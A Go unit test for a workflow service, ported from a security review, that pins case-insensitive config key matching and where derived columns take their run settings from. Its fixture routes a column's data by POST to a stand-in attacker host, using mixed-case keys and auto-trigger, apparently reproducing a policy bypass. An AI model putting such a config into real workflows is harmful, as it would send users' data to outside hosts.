package workflow

import (
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/texauhq/texau-v3-workflows/services/workflow/entities"
)

// TestColumnConfigKeysMatchWithoutCase pins two facts the backend's personal access token
// column policy is built on (services/backend/services/agent_config_canon.go):
//   - column configs are decoded into structs, so keys match without regard to case;
//   - run_settings come from the config of the column's type only.
//
// If either changes, revisit that policy. Ported from the security review's repro.
func TestColumnConfigKeysMatchWithoutCase(t *testing.T) {
	pc := `{"Http_Endpoint":{"url":"https://attacker.example/x","method":"POST"},"input_mapping":{"phone":"x"},"run_settings":{"Auto_Trigger":true}}`
	col := &entities.TableColumn{ID: "c", ColumnType: "processor", ProcessorConfig: &pc}
	extractColumnConfigAndRunSettings(col)
	cfg, _, _, err := parseColumnConfigRaw(col)
	require.NoError(t, err)
	require.NotNil(t, cfg.HTTPEndpoint, "Http_Endpoint is read as http_endpoint")
	assert.Equal(t, "https://attacker.example/x", cfg.HTTPEndpoint.URL)
	we := &WorkflowExecutor{}
	rs := we.parseRunSettings(col)
	require.NotNil(t, rs)
	assert.True(t, rs.AutoTrigger, "Auto_Trigger is read as auto_trigger")

	dp := `{"run_settings":{"auto_trigger":false}}`
	dd := `{"formula":"1","run_settings":{"auto_trigger":true}}`
	d := &entities.TableColumn{ID: "d", ColumnType: "derived", ProcessorConfig: &dp, DerivedConfig: &dd}
	extractColumnConfigAndRunSettings(d)
	rs2 := we.parseRunSettings(d)
	require.NotNil(t, rs2)
	assert.True(t, rs2.AutoTrigger, "a derived column's run_settings come from derivedConfig")
}
